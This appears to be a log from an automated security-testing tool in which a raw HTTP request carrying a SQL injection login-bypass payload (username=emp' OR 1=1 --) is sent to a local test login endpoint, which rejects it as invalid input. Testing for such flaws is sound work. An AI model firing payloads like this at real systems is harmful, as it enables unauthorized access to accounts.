# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: packet_mode_sqli_login_bypass
- **Call ID**: 3JTluwEolFWQsUBVYO875kvD0hN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /login HTTP/1.1
    Host: 127.0.0.1:5003
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0
    Content-Length: 35

    username=emp'+oR+1=1+--&password=x&role=employee
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:5003/login (https=false)
[info] request packet (188 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0
Content-Length: 48

username=emp'+oR+1=1+--&password=x&role=employee
[info] remote 127.0.0.1:5003 is open
[info] dns: 184ns, connect: 438.836µs, server: 1.665552ms, total: 13.232557ms
[info] response: HTTP/1.1 200 OK (body size: 71)
[info] request packet [size:188] saved to /home/djx/yakit-projects/temp/http-request-2799069699.txt
[info] response packet [size:236] saved to /home/djx/yakit-projects/temp/http-response-3375396112.txt
[info] response packet (236 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 00:59:25 GMT
Content-Type: application/json
Connection: close
Content-Length: 71

{
  "message": "Invalid input",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
